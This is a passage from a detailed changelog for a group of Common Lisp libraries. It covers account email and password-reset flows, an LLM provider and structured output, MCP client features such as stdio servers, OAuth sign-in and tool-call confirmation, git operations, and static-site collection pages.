  thunk as it is, so a store an app wrote itself keeps working unchanged. The in-memory store
  implements them under its recursive lock, keeping a copy of the subject's observations and the
  thread's progress to put back on a non-local exit; `praxeon/memory-db` uses
  `conn:with-transaction` under its recursive lock, a savepoint inside an app's own
  transaction.

- **hyperion/auth-db: email confirmation, change of address and password reset** (#690).
  `issue-confirmation` and `confirm-email` confirm an account's address, and `email-confirmed-p`
  and `user-email-confirmed-at` report it. `request-email-change` (which requires the current
  password unless `:password :skip`), `confirm-email-change` and `revert-email-change` move an
  account to a new address, with a revert link to the old one that ends every session of the
  account. `set-email` is the operator path and requires `:actor`. `issue-password-reset` and
  `reset-password` reset a password. A change of address cancels the account's unused
  confirmation, change and reset tokens. Tokens are stored as SHA-256 hashes, and a failed one
  signals `invalid-token` with a reason. A user is sent at most 5 tokens of one purpose an hour
  (`too-many-tokens`); the limit and the lifetimes (24 hours, 1 hour for a reset, 7 days for a
  revert) are `make-db-auth` keys. `email-history` reads the log of confirmations and changes,
  and `prune-email-tokens` deletes expired tokens. The functions return the tokens and the app
  sends the mail.
- **hyperion/session: `end-sessions`** ends every session that holds a given value under a
  key, such as one user's sessions under `:user-id`, except the one named by `:except` (#690).

- **praxeon/llm: a `meta` impl for Meta's Model API (Muse Wonder)** (#678). Select it with
  `PRAXEON_LLM_IMPL=meta` or, for one role, `PRAXEON_<ROLE>_IMPL=meta`. It is an
  `openai-compatible` provider with `https://api.meta.ai/v1` as its default base URL and
  `muse-wonder-1.0` as its default model. The key is read from `PRAXEON_META_API_KEY` and is
  required: a role on `meta` with no key signals `missing-provider-key` at construction.
  Meta's API accepts only `tool_choice: "auto"`, so `supports-tool-choice-p` is false for
  `meta`, and a forced tool choice passed to `complete` signals `tool-choice-unsupported`
  before a request is sent. `generate-structured` works on `meta` through `response_format`
  (#680, below). `PRAXEON_META_MODEL` and `PRAXEON_META_BASE_URL` override the defaults.
- **praxeon/llm: `generate-structured` works on providers that take a schema as
  `response_format`, including `meta`** (#680). A new generic, `supports-response-format-p`
  (false by default), says whether a provider can be asked through the other new generic,
  `complete-with-schema`, for a reply whose text is a JSON object in a schema. `meta` says yes.
  `generate-structured` still forces a tool call wherever `supports-tool-choice-p` is true; it
  uses `response_format` only for a provider that cannot force one, and signals
  `tool-choice-unsupported` as before when neither is supported. A reply whose text is not a
  JSON object, or does not match the schema, is a rejected attempt with the same
  `structured-result-rejected`, `re-ask`, `structured-result-invalid` and
  `structured-result-truncated` as a bad tool argument; the reports of
  `structured-result-invalid` and `structured-result-truncated` now say "result" and "reply"
  rather than "call". A provider says which schemas it refuses through a third new generic,
  `response-format-schema-problem`; `meta` refuses a recursive one, and the refusal is
  signalled as the new condition `unsendable-schema` before anything is sent.
  `openai-request-body` takes a new `:response-format` argument.

- **klio: a collection name may not end in `.` or be a Windows device name** (#631).
  `make-site-options` refuses a `:collections` name with a segment that ends in `.`
  (Windows strips it, so `roles.` and `roles` would be one directory) or whose name before
  its first `.` is `CON`, `PRN`, `AUX`, `NUL`, `COM1` to `COM9` or `LPT1` to `LPT9`
  (`nul.txt`, `com1`), compared without regard to case. The rule applies on every operating
  system, so a site behaves the same everywhere. A space was already refused.
- **praxeon/mcp: on Windows, a local server and the processes it starts are ended together**
  (#599). Each server started for a `:command` connection is put in a job object that ends every
  process in it when the job is closed. `close-client`, a server that exits by itself, and the
  image's exit therefore also end what the server started, such as the program behind an `npx`
  or `.cmd` launcher. A server that exits by itself has its job closed within about 0.25
  seconds, by a thread that checks whether the server process is still running. A server that cannot be put in a job runs anyway, and the warning
  "local server is not in a job object" names its pid and the Win32 error code; such a server is
  ended alone with `TerminateProcess`, as before. A server ended through its job exits with
  code 1. `praxeon/mcp` now loads `aion/windows` on Windows.
- **aion/windows: job objects** (#599). `make-kill-on-close-job` creates a job that ends its
  processes when its handle is closed, `assign-process-to-job` puts a process in it by pid, and
  `terminate-job` ends its processes and leaves it open. Each signals `win32-error` when Windows
  refuses.

- **mnemosyne/conn: `connection-open-p` and `pool-backend`** (#636). `connection-open-p` tells,
  after a `db-error`, a connection Postgres has ended from a statement that failed on a working
  one: the first reads as closed, the second as open. It reads the client's state and sends
  nothing. `pool-backend` returns the backend a pool opens its connections from.

- **klio: a site can give a collection its own listing page, with `:collections`** (#557). Each
  collection named there gets a listing at `/<name>/`, paginated with `:per-page`, in the order
  the entry gives (`("roles" :sort-by "start" :order :descending :then-by "title")`), rendered by
  `:collection-theme` (default `klio:default-collection-theme`), with `klio:collection-url` for
  links. Off by default: without `:collections` nothing changes, and a hand-written listing
  document keeps working. A name is `/`-separated segments of letters, digits, `.`, `-` and `_`,
  none empty or starting with `.` or `_`. `make-site-options` refuses any other name, a name at
  or under the tag prefix, the page segment or another listed collection's page segment
  (`tags/lisp`, `page/2`), and a name given twice, without regard to case. `export-site` refuses
  two pages that cannot both be written, before anything is written: a listing and a document
  keyed `<name>/index`, or a collection named `one.html` and the document `one`.

- **praxeon/mcp: an ordinary call that asks for input can be answered, through an `:on-elicitation` handler** (#626).
  - `make-connection` takes `:on-elicitation`, a function of a plist (`:key`, `:mode`, `:message`, `:schema` or `:url`, `:method`, `:connection`, `:principal`) that returns `(values action content)`, and `:input-rounds`, the most retries one call makes, three by default. `:on-elicitation` needs `:elicitation`.
  - A `tools/call`, `resources/read` or `prompts/get` that answers `input_required` is sent again with the handler's answers in `inputResponses` and the result's `requestState` echoed exactly. Without a handler it still fails as not run.
  - A request the app cannot be asked (sampling, roots, an undeclared mode, a malformed elicitation), an answer that cannot be sent, a `requestState` that is not a string, or a server still asking after `:input-rounds` retries fails the call as not run. A handler that signals ends the call with its condition.

- **praxeon/mcp: a task can ask the user for input, and the app answers it** (#563).
  - `make-connection` takes `:elicitation`, a list of the modes `:form` and `:url`. It declares the elicitation client capability for them; sampling and roots are never declared. Without it nothing changes.
  - A task whose `tasks/get` says `input_required` with elicitation requests in declared modes sends a `:task-input-required` event per key not shown before, with `:input-key`, `:mode`, `:message`, `:schema` or `:url`, and `:task`. A request this client did not declare, or a malformed one (a form request without `requestedSchema`, a url request without `url`), still cancels the task with `:task-input-refused`.
  - `answer-task-input` sends the app's answer (`:accept` with content for a form-mode request, `:decline` or `:cancel`) with `tasks/update`, taking the task object the event carried. It checks with `tasks/get` that the key is still outstanding on the server first, and sends no answer otherwise. After an app restart, an unanswered key is not asked again; it is answered cancel when `:input-timeout` (ten minutes by default) passes, with a `:task-input-expired` event.
  - The task record has a new field, `task-inputs`, written by `task-to-json`; a record written before reads as having none.
  - An ordinary call that answers `input_required` can be answered too, through `:on-elicitation` (#626); see that entry.

- **aion/libgit: fetch, fast-forward pull and push** (#429). `set-remote` names a remote and
  `remote-url` reads one back. `fetch` updates `refs/remotes/<remote>/`. `pull` fetches, then
  fast-forwards HEAD's branch and checks it out, returning `:fast-forwarded` or `:up-to-date`
  with the commit id; given `:branch` in a repository with no commits yet, it moves HEAD onto
  that branch. `push-branch` pushes HEAD's branch, or `:branch`, to the branch of the same name.
  The credential is an argument: `:credentials` takes a `credential` from `make-credential`
  (a user name and a token, which may be an `aion/secret:secret`), or a function of the URL and
  user name that returns one. It is offered at most once, and a remote that refuses it signals
  `authentication-failed`. Other failures are conditions too: `not-fast-forward` and
  `checkout-conflict` from `pull`, which then change nothing but the remote-tracking branch,
  `push-rejected`, `detached-head` and `branch-not-checked-out`. `:follow-redirects` defaults
  to `:none`, so a redirect to another host is refused. libgit2 v1.9.5 fixed GHSA-2889-x8f6-mc4x
  (CVE-2026-53586) by asking the credentials callback with the redirected URL, but its own
  default still follows an offsite redirect on the first request, so the default here keeps a
  fixed credential from reaching another host. On Windows libgit2 does not follow a redirect to
  an http address at all. GHSA-h7gc-w2gg-p9xp (CVE-2026-53583, an inverted certificate IP check
  in the OpenSSL stream) was fixed in v1.9.5, and the pin is 1.9.7, so `aion/libgit` does
  nothing about it. Looking a credential up in `hades/credentials` is left to the caller until
  #357 lands.

- **klio: `export-site` takes `:assets`, a directory of the site's static files that is copied
  into the export** (#557). Every file is copied at its path relative to that directory, after
  `:clean t` has emptied the export, so a site no longer re-copies its stylesheet and images
  after each export. Dot-names are copied too, for `.well-known/`. `export-refused` is signalled,
  before anything is written, when the directory does not exist, when it holds or is inside the
  export directory (compared without regard to case on Windows and macOS), when it holds a link
  (a junction or symbolic link, which could lead outside it), when a file or directory name in it
  holds `*`, `?`, `[`, `]` or the escape character (`^` on Windows, `\` elsewhere), which a Lisp
  pathname reads as a wildcard, or when an asset and a page cannot both be written: the same path, or one under the other,
  such as `one.html/image.png` beside the page `one.html` (compared without regard to case). The
  returned list names the pages, then the assets.

- **klio: `klio:collection` and `klio:tree-collection` take `:then-by`, a second field that orders
  documents tied on `:sort-by`** (#557). It sorts in the same direction as `:order`, with a
  document lacking it last among the tie, and it also orders the documents that lack the
  `:sort-by` field. `:then-by` without `:sort-by` signals an error. Without it, ties keep
  ascending key order under both `:ascending` and `:descending`, as before. That rule is now in the README, so a site that worked around it can
  replace the workaround with `:then-by`.

- **praxeon/observe: running `distil` automatically over a conversation, off the request
  path, into observations of that conversation** (#317, step A). `make-observer` takes a
  provider, a store, a subject and a thread, and `observe-turn` is called with the thread's
  history after each turn and returns at once. When the messages past its mark reach `:step`
  estimated tokens (6,000 by default), it distils them on a thread of its own, one window at a
  time, writes each into the thread's scope with a provenance naming the conversation and the
  messages' range, and moves the mark past it. A window is whole exchanges up to `:step` tokens
  (`praxeon/prompt:exchanges`), so a tool call and its result are never in two windows.
  - The mark moves only past a window that was written, or given up on after `:max-attempts`
    failures (3 by default). A provider error, a store error part-way through the writes, or a
    failed support check is retried after `:retry-delay` seconds (2 by default), and each later
    retry waits twice as long. A retry does not store an observation twice, and it runs the
    window's promotion again. A window given up on is recorded in `observer-skipped` as
    `(from through tries)`, message positions counted from 1, and each later run tries it again
    until `:max-attempts` runs have given up on it. Every failure is counted in
    `observer-failures`, with the last in `observer-last-error`.
  - The mark and the skipped windows are kept in the store (`thread-progress`) after each
    window, and a new observer starts from them. So a restart neither distils the thread again
    nor passes a window that was given up on or that the process ended part-way through.
    Observations the app wrote into the thread itself do not move the mark, except at an erasure
    (below). A progress write that fails is made again at the next `observe-turn`, even one with
    no new message; until it is made, a stop, a restart or a new observer distils that window
    again. Progress is merged with the store's, never written over it: a run starts by merging,
    and each save merges again, so, through one store object in one process, the stored mark is
    never lowered and newer progress at an equal mark is kept. Up to the smaller of two records'
    marks, a message stays skipped only when both records hold a skipped window over it: for
    each pair of overlapping skipped windows the merge keeps their overlap, and a window of the
    further record that crosses the smaller mark is split there. A record that holds a skipped
    window past its own mark, as an observer made with a lower `:mark` does, counts as reaching
    that window's end. So where two observers cut the same messages into different windows no
    message is left undistilled and uncovered, and no message one of them has since distilled is
    put back to be retried. A run whose first read of the store's progress fails ends there.
  - One observer of a thread runs at a time in a process: `observe-turn` starts nothing while
    another observer of the same store object, subject and thread holds the thread, even when
    both are called at the same moment, so an app may make an observer per request.
    `running-observer` names the observer holding a thread. A refused call is logged and does
    nothing else; a refused `:flush` is not queued, so flush again once `running-observer`
    returns NIL. Observers of one thread through two store objects over one database, or in two
    processes, are not coordinated.
  - `forget-subject` refuses, with `observer-running` naming the thread, while an observer of the
    subject is running in this process through the same store object; stop it with
    `stop-observer` on `running-observer` and call it again. Observers through another store
    object over the same database, or in other processes, cannot be seen, and the app stops them
    first. On `praxeon/memory-db` the check and the erasure hold the store's lock together, and
    the erasure is one transaction, a savepoint inside a transaction the app opened with
    `conn:with-transaction`. A transaction begun with a raw `BEGIN` is not seen: on SQLite the
    call then signals and changes nothing, and on Postgres the call's `COMMIT` ends the app's
    transaction, so the app's earlier writes commit, and no error is raised.
  - `forget-subject` erases the subject's observations, as before, and leaves each of its
    threads' progress records as the mark alone: the subject's id, the thread's id and a count
    of messages, with no skipped windows and no content. The mark is at least the last message
    the thread's erased observations cited, counting only provenance that names the thread
    itself, so a progress write that failed before the erasure does not let erased content be
    distilled and written again; for the same reason a thread with observations and no record
    gets one. An app that writes observations into a thread cites the thread's message
    positions, counted from 1. Even then, a cited position past the observer's mark, such as a
    correction the app makes at a later message, raises the mark past messages that were never
    observed, and they are not observed afterwards. It does not erase
    the app's own transcript. Messages up to the mark are not observed again: an observer that
    held skipped windows from before drops the parts up to the mark at its next run and keeps
    the parts past it, which were never written, and a new observer starts at the mark. Later
    messages are observed normally. A conversation continued after an erasure with a shortened or
    replaced transcript uses a new thread id, because the stored mark wins over a lower `:mark`, and
    the transcript's first messages would otherwise never be observed.
  - A skipped window is retried only while no later window has been written to the thread, and
    then it is distilled and promoted as if it had never been skipped. Before a window's
    observations are first written, in a run or in a retry, every open skipped window before it
    is closed, whatever its tries, and the progress is saved. The progress is also saved there
    while the observer is unsaved and a closed skipped window lies before the window, because the
    store may lack that closure. If that save fails, the model's answer for the window is
    discarded and nothing of it is written; no try is counted, the mark stays where it was, and
    the run ends, so no later window in the same run can close the window that was not written.
    The window's line in the log has outcome `:unsaved`, and the next run asks the model again
    (#622). So while progress writes keep failing and a skipped window lies before the next
    window, each turn makes one model call whose answer is discarded, and no later window is
    written until a progress write succeeds. An observer with no skipped window before the next
    window keeps writing observations while progress writes fail. A closed window is never
    retried, and
    `observer-skipped` shows it as `(from through tries :closed)`. A window is closed this way
    even when the later window's write then fails. Whether a window is closed comes from the
    progress record alone, not from the thread's observations,
    so an observation the app writes into the thread closes nothing, and erasing a later
    window's observations reopens nothing. A window whose tries are spent, with no later window
    written, stays open and is not tried again.
  - `make-observer` refuses `:accept`, `:promote`, `:promote-accept`, `:reflect-accept` or
    `:reflect-accept-protected` that is not a function or the name of one, including a symbol
    that names a macro or a special operator, such as `when`.
  - If the observer's thread cannot be made, `observe-turn` signals the error and gives back its
    claim on the conversation, so a later call can start a run. The claim, the thread and its
    recording are one step with interrupts deferred, so a deadline around the app's request
    neither gives back the claim while the thread runs nor keeps it with no thread. The thread
    unblocks interrupts as it starts, so after such a deadline `stop-observer` can still end it,
    and a timeout inside the provider's own call still fires.
  - `stop-observer` gives back the claim once the thread it ended has stopped, so
    `running-observer` no longer names the observer. When the thread has not stopped 5 seconds
    after `:timeout`, it returns NIL with the claim still held. `stop-observer :timeout 0` ends
    the run without waiting first and returns NIL, as for any timeout that passes, instead of
    signalling a `type-error`; `await-observer :timeout 0` only reports whether a run is going,
    and `:timeout nil` waits with no limit.
  - A proposed replacement is applied only when `:accept` allows it. A thread observation also
    becomes a fact about the subject only when `:promote` allows it, and by default nothing
    does. A fact the subject already holds is not stored again. A promoted observation is
    matched to the subject facts it descends from: those whose content is its own or that of any
    thread observation it corrects, through any chain of corrections, superseded facts included,
    whoever wrote them. When there are any and the observation corrects a thread observation, it
    replaces their current successor only when `:promote-accept` allows it; when it corrects
    nothing it restates an old value and is not promoted. Otherwise nothing is promoted, so the
    subject never holds a fact and its correction as two current facts. The chain is followed
    within one thread: a correction refused in one conversation can still reach the subject when
    another conversation states the corrected value with nothing to link it. A thread fact that
    contradicts a subject fact with no such link is promoted beside it; `:promote` has to judge
    that case. The subject then holds both as current facts, and when a later correction's chain
    reaches several current facts, only the first is replaced and the others stay current.
  - `:verify`, a provider, drops proposals the window does not support, judging their content,
    kind, date and any claim to replace an earlier observation.
  - `stop-observer` stops it at shutdown, `observer-stuck-p` reports a call running past
    `:window-timeout`, `observe-turn :flush t` distils the last messages below a step, and each
    window writes one `aion/log` line of counts.
  - `praxeon/memory` has a thread scope: an observation's `thread` is NIL for a fact about its
    subject and a thread's id for an observation of that thread, and `observations-of :thread
    :all` reads both. The in-memory store is now safe to share between threads.
  - A provenance can name a range of turns with `:through`.
  - `distil`'s tool takes an optional `applies_from` date, which becomes the observation's
    `valid-from`; `distil` takes `:today` to tell the model the date (the observer passes the
    time `observe-turn` was called, in UTC); a date that cannot be read drops only its own
    proposal, and so does an `applies_from` that is a number, an array, an object or `true`.
    JSON null, `false` (which jzon reads as NIL) and an empty string mean no date.
    `apply-distillation` takes `:thread`.
- **praxeon/observe: `reflect` condenses a scope's observations once they pass a threshold**
  (#317, step B), 40,000 estimated tokens by default. A model returns condensed observations,
  each naming the observations it replaces, and each is written only when the app's `:accept`
  allows it; one that would merge a correction, or an observation at or above `:protect-value`,
  also needs `:accept-protected`. Both refuse by default. `reflect` signals when the model's
  answer cannot be read.
  - **What counts toward the threshold** is the observations `reflect` may condense on `:accept`
    alone (`praxeon/observe:condensable-tokens`): corrections and observations at or above
    `:protect-value` are left out, so a scope of corrections is not reflected on over and over.
    `:floor` raises the threshold for one call.
  - **An item that does not condense is not written:** one with a single source, or one whose
    content is not shorter than its sources' contents together. An item `condense` refuses is
    logged and the other items are still written. `reflect` returns the observations written,
    the condensable tokens left, and whether the model was asked.
  - **An observer made with `:reflect-threshold`** (NIL or a positive integer) reflects on its
    thread once at the end of a run that wrote a window, after the windows' progress is saved,
    with `:reflect-accept`, `:reflect-accept-protected` and `:reflect-protect-value` (NIL or a
    number) as `reflect`'s accept functions and protect value. The reflection counts as an attempt
    for `observer-stuck-p`, and `stop-observer` can end it without losing the run's saved mark.
    After a reflection, written or not, the next waits until the condensable tokens have grown by
    another threshold past what it left. A reflection that fails is counted in
    `observer-failures` and logged, and the windows stay written. `make-observer` refuses a
    store with no `condense` method when `:reflect-threshold` is given.
  - `praxeon/memory:condense` replaces several current observations in one scope with one,
    which supersedes them and records their ids in `observation-condensed-from`, so `recall
    :as-of` before still returns them. Its kind defaults to `:correction` when any source is a
    correction, and its value to the highest of the sources' (`condensed-kind`,
    `condensed-value`), so a condensation keeps the protection its sources had. It checks that every source is still current and writes
    in the same step: under the store's lock, and on the SQL store in one transaction whose
    updates change a source only while it is still current. The SQL store computes the
    condensed observation's embedding before taking the lock. It refuses a source named twice.
    An app's own memory store implements `condense` before it can be reflected on. A promoted
    correction of a condensed observation is matched to the subject facts its sources came from.
  - `praxeon/memory:observations-from-conversation` returns every observation that came from a
    conversation, including those condensed from one, at any depth: what an erasure of the
    conversation has to find (#150).
- **`scripts/build-installer.ps1` and `scripts/build-dmg.sh` read the bundle's `RELEASE` file,
  which `scripts/build-desktop-app.lisp` writes when given `--product`, `--display-name` or
  `--default-channel`** (#408).
  - Both refuse a bundle whose `RELEASE` names a product or version other than the one the
    bundle gives: the bundle directory's name for the installer, and the launcher's name and
    the `VERSION` file for the dmg script. An app packaged under another name registers under a
    key its updater does not read, so rebuild rather than rename a bundle directory.
  - `build-dmg.sh` names the `.app` after `RELEASE`'s `display-name` when `--display-name` is
    not given. A `--display-name` on the command line still wins. Either way, it refuses a
    display name that contains a slash or starts with a dot or a dash, which would name a
    directory outside `--out` or a hidden one, or reach `tar` as an option. It applies
    `build-desktop-app.lisp`'s rule for `--display-name` (1 to 128 characters, no control
    characters) to a name given on its own command line, and it XML-escapes the name in
    `Info.plist`, which a name with `&` or `<` used to make malformed. A `RELEASE` file saved
    with CRLF line endings is read correctly.
  - On Windows one name is still both the `HKCU\Software\<name>` key and every name the user
    sees. `RELEASE`'s `display-name` is not used there.
  - `build-installer.ps1 -Describe` and `build-dmg.sh --describe` check a bundle and print the
    product, version and executable or display name they would build with, without building
    anything. Neither needs a packager, and `--describe` does not need macOS.
  - A bundle without `RELEASE` is packaged as before.
- **praxeon/mcp: agents can use the tools of a local MCP server that the app starts as a child
  process and talks to over stdio** (#527, part 5).
  - `make-connection` is now a function, not only the structure's constructor, and takes
    `:command` (a list of strings: the program and its arguments) in place of `:url`, with
    `:directory`, `:environment`, `:stderr` and `:restart`. It refuses `:url` and `:command`
    together, and refuses `:token-source` and `:per-user` with `:command`, because a server over
    stdio takes its credentials from its environment. The accessors `connection-command`,
    `connection-directory`, `connection-environment`, `connection-stderr` and
    `connection-restart` are exported.
  - The server's process gets only the variables `+stdio-environment+` lists from the app's
    environment, plus the connection's `:environment` alist. The list is the MCP TypeScript
    SDK's `DEFAULT_INHERITED_ENV_VARS` (#604). On Linux and macOS that is `HOME`, `LOGNAME`,
    `PATH`, `SHELL`, `TERM` and `USER`, to which praxeon adds `LANG` and `TMPDIR`. On Windows
    it is 18 names, including `APPDATA`, `LOCALAPPDATA`, `PROGRAMDATA`, `SYSTEMROOT`, `TEMP`
    and `USERPROFILE`. A value that starts with `()`, an exported bash function, is not passed.
    `:environment :inherit` passes the whole environment.
  - The client finds the server's era with `server/discover` and falls back to `initialize` for
    a legacy server. A request that times out after it was written gets
    `notifications/cancelled`; one that times out while still queued fails as not run and is
    never sent. A line longer than `:max-body-bytes` octets, counted as received, is dropped.
    `client-era` and `client-protocol-version` describe the running server: once a request finds
    that it has exited, they are NIL until a new server's handshake succeeds (#610), and after
    `close-client` they are NIL (#601). The server's stderr is discarded, or appended to the
    `:stderr` file, and never logged.
  - With `:restart t`, the default, a server that exits is started again at the next request,
    at most 3 times in any 60 seconds. With `:restart nil`, every later request fails as not
    run until the app closes the client and makes another.
  - `close-client` (new) closes the server's stdin, waits `*stdio-close-seconds*` (5), sends
    SIGTERM, waits `*stdio-term-seconds*` (2), then sends SIGKILL, to the server's process
    group. Running servers are closed the same way when the image exits, so a client stays
    reachable until `close-client`. On Windows the server runs in a job object, and ending it
    ends the processes it started too (#599); see the entry under Added.
  - A server's pipes are closed only once its reader thread, its writer thread and the client's
    cleanup are all done. A writer still blocked 2 seconds after the server is finished,
    because a process the server started holds its stdin and does not read it, is ended, and
    that process is not signalled (#601). Ending the writer closes the server's stdin, so a
    process that also holds the server's stdout and waits for the end of stdin exits, and the
    reader thread ends with it (#628).
  - `list-tools`, `call-tool`, `grant-tools`, resources, prompts and tasks work over stdio
    unchanged. `praxeon/docs/mcp.md`, "Local servers over stdio".
- **praxeon/mcp: an app can add an MCP server's resources to an agent's context, and get its
  prompts** (#527, part 4).
  - `list-resources` and `list-resource-templates` follow pagination.
  - `expand-uri-template` expands RFC 6570 templates at levels 1 and 2, with variable names as
    section 2.3 defines them (dotted segments and percent-encoded octets), and refuses the rest.
  - The text of `sign-in-needed` says the connection's server needs a sign-in, not "this tool",
    since resources and prompts can need one too.
  - `read-resource` returns a resource's contents. Binary content is kept only as its length.
    A missing resource signals `resource-not-found`, and a reply with a malformed content fails
    whole rather than returning part of the resource. A resource is always read through its
    server, even when its URI is `https://`.
  - `add-resource` adds one context item per content. Each item's text starts with a line
    naming the resource and its connection, and saying the text is data from that server, not
    instructions. A second `add-resource` of the same resource replaces the first, and
    `remove-resource` takes it out. A content larger than the agent's context budget signals
    `resource-too-large`, and nothing is added. The items stay for every later turn whoever
    its principal is, so add a per-user resource only to an agent that serves that user.
  - `list-prompts` and `get-prompt` return a prompt's messages as `praxeon/llm` messages.
    `get-prompt` refuses a missing required argument before sending anything, and fails a reply
    with a malformed message rather than leaving the message out.
  - `prompt-input` turns a prompt whose messages are all the user's into the input of
    `run-turn`, and signals `prompt-has-assistant-messages` for a scripted exchange.
  - Only the app adds resources; the model cannot read one itself. Subscriptions, completions
    and caching are not supported. See `praxeon/docs/mcp.md`.

- **`build-desktop-app.lisp` sets the update settings in the image it dumps** (#408).
  - New options, in `scripts/release-settings.lisp`. Each sets its variable only when it is
    given, so a build without it keeps the value the app set in its own source:
    - `--product NAME` sets `hyperion/update:*app-name*`. For now it must equal `--name`,
      because the installer still takes its name from the bundle directory.
    - `--display-name TEXT` is written to the `RELEASE` file.
    - `--public-key-file PATH` sets `*public-key*`. With `--release` and no key file, the
      `OURANOS_PUBLIC_KEY` environment variable is read; without `--release` it is not. The key
      must have the form `scripts/update-manifest.lisp keygen` prints, and is checked with
      `aion/signature` before it is set.
    - `--update-source github=URL` and `--update-source s3=URL` set `*update-source*`. Given
      more than once, they are tried in the order given. The URL must be https.
    - `--default-channel NAME` sets `*default-channel*`.
    - `--release` refuses to build without a key and a source.
  - A bad option stops the build with exit code 2 before anything is built.
  - A release option given for an app that does not load `hyperion/update` stops it with exit
    code 3.
  - The bundle gets a `RELEASE` file with a `version` line and a `product`, `display-name` or
    `channel` line for each of those options given, written after the settings are set in the
    image. With none of those three given, there is no `RELEASE` file.
  - A key file may hold one key, until key rotation is decided.
  - New `hyperion/update:*default-channel*`, default "stable". `check-for-update` and
    `apply-update` use it when no `:channel` is given, and so does `update-router` when it is
    given no channel.
- **aion/fs: `make-temporary-directory` creates a new temporary directory that no other process
  is given** (#515). It is named after a prefix, the process id and a counter of the process's
  own, and it counts as made only when this call created it, so two processes started at the same
  moment never share one. The prefix must be one plain name: one with a path separator, a colon,
  a wildcard, or `.` or `..` alone is refused. The test fixtures in `hyperion/server-uv/tests`, `hyperion/tests` and
  `klio/tests` that made a directory by deleting a file from `uiop:tmpize-pathname`, or named it
  by the time and a counter, use it now; the first of those patterns failed when two suites
  started together on one machine.
- **praxeon: a means can require the user's confirmation before it runs** (#531, part of #64).
  `register-means :confirm` (T, or a function of the arguments returning an estimate plist) marks
  a means. `run-turn :on-hold` is the app's policy: NIL, the default, runs no held call and tells
  the model no confirmation was available; a function returns `:approve`, `:decline` or `:hold`;
  `:hold` ends the turn with `(values nil :held held-turn)`. The app stores the held turn
  as JSON text (`held-turn-to-json`, `held-turn-from-json`) and continues the turn with
  `continue-turn` and the user's decision, from any request or thread or after a restart. A
  decision is recorded once through the app's `:claim`, so an approved call runs once even when
  two decisions arrive together. `continue-turn` checks the principal (`wrong-principal`), the
  agent, and that the held turn's calls, their means, their order and their arguments are the
  ones in the history's model message (`held-turn-mismatch`). `run-turn` signals
  `held-turn-required` when the history ends with undecided held calls and no `:held` is given;
  `abandon-held-turn` closes one, and returns `(values nil :already-decided decision)` with the
  decision recorded first when the turn was decided before.
  The events `:tool-held` and `:tool-decided` record what was asked and decided, with the
  tool-call id under `:id` and the held turn's id under `:held`. Without `:claim`, decisions
  are kept in a table in the process that is never emptied, so a long-running server supplies
  its own. `run-turn-through` takes the same arguments and returns the held turn as a third value. A
  delegated sub-turn inherits a blocking `:on-hold`, not `:hold`. A turn with no principal holds
  nothing. A turn continued after a call held on its last step runs the decided calls and then
  signals `deliberation-failure`, as an ordinary turn does after its last step, without asking
  the model again. See `praxeon/docs/confirm.md`.
- **praxeon/mcp: `grant-tools :confirm`** (#531), a list of the server's tool names to hold, or
  `:all`. Such a tool is registered with `:confirm t`, and after a refused token it is not sent
  again: the token is refreshed and the call fails as not run, telling the model the user can
  ask again. `call-tool` takes `:held` for the same rule. Any other `:confirm` value, or a name
  that is not among the granted tools, signals an error and registers nothing, because a
  misspelt name would let the tool it meant run without confirmation.
- **aion/oauth: sign an app's users in to other services with OAuth 2.1** (#527, part 2). A new
  opt-in system, in aion so that hermes can use it too.
  - `make-broker` holds the app's settings and a store: `:redirect-uri`, `:client-name`,
    `:application-type`, `:client-metadata-url`, `:pre-registered`, `:timeout`,
    `:sign-in-lifetime`, `:metadata-lifetime` and `:metadata-grace`.
  - `start-sign-in` returns the URL to send a user's browser to, and the scopes it requests.
    `finish-sign-in` takes the parameters the browser came back with and the principal of the
    session it came back in; both refuse a NIL principal. `access-token` returns a principal's
    token for a connection, refreshing it when it has expired; `refresh` and `disconnect` do what
    they say, and both take `call-with-refresh-lock`, as does storing a new sign-in's tokens.
  - `discover`, `canonical-resource` and `parse-challenge` are exported for an app that needs
    them. `parse-challenge` reads the Bearer challenge only where a challenge starts, so the
    word bearer inside another challenge's quoted parameter is not taken for it. The conditions are `oauth-error`, and under it `unknown-sign-in`, `wrong-user`,
    `sign-in-failed`, `metadata-refused`, `url-refused`, `no-client` and `refresh-failed`.
  - The store protocol (`get-token`, `put-token`, `delete-token`, `get-client`, `put-client`,
    `delete-client`, `put-pending`, `take-pending`, `call-with-refresh-lock`) is implemented by
    the app, over its own storage. `delete-client` takes the client id and deletes only on a
    match, as one step. Every slot of `token-set` and `pending` is exported, with `make-token-set` and
    `make-pending`, so a store can keep both as strings. `memory-store` is for tests and
    one-process apps, and drops expired pending sign-ins.
  - It follows the MCP authorization specification, revision 2026-07-28. Metadata is checked;
    the resource URL and every URL from a server must be https, or http on a loopback host,
    and are fetched through `fetch-public` with no redirects; the `iss` response parameter is checked; a token response
    must say `token_type` Bearer; and the client id comes from a pre-registered client, a client
    ID metadata document at an https URL (`client-metadata-document`), or a dynamic
    registration. A token is sent only while the resource's metadata, cached for
    `:metadata-lifetime`, still names the issuer that issued it; a failed fetch never renews the
    cache. A refresh refused with `invalid_grant`, `invalid_client` or `unauthorized_client`
    deletes the tokens, and `invalid_client` also forgets a client registered dynamically, when
    it is the one those tokens were issued to, so the next sign-in registers a new one. See
    `aion/docs/oauth.md`.
  - Every request has an overall deadline, one second past the broker's `:timeout`, so a server
    that sends a byte now and then cannot hold a sign-in or a refresh, and its lock, for longer.
    A request given up at its deadline keeps running until the server finishes; when
    `aion/oauth::*max-abandoned-requests*` (8) of them are still running for one host, a new
    request to that host signals `oauth-error` without being sent. Other hosts are not affected.
  - Not on Windows yet: like `fetch-public`, it signals `pinned-connect-unsupported` there.
- **hyperion/oauth: the routes an app mounts for aion/oauth** (#527, part 2).
  `sign-in-return-handler` finishes a sign-in at the redirect URI, for the principal that
  `:principal-of` reads from the request's session. `client-metadata-handler` serves the app's
  client ID metadata document.
- **praxeon/mcp: MCP servers that require an OAuth sign-in** (#527, part 2).
  - A token source is now anything that implements `token-for`, as functions already do. An
    error from a token source, a plain function included, now fails the call with
    `request-failed` and outcome `:not-run`; before, it reached the caller.
  - A source may implement `token-refused`, so that a request the server refused with a 401
    or 403, the legacy `initialize` included, is sent once more with the token it returns. A
    `token-refused` that fails gives `:not-run`, not a request to sign in.
  - `oauth-token-source` gives each principal's tokens from an `aion/oauth` broker, refreshing
    them as needed.
- **praxeon/mcp: agents can use the tools an MCP server offers** (#527, part 1). A new system,
  `praxeon/mcp`, talks to MCP servers over Streamable HTTP, in the current revision of the
  specification (2026-07-28) or, when a server does not understand it, in the legacy
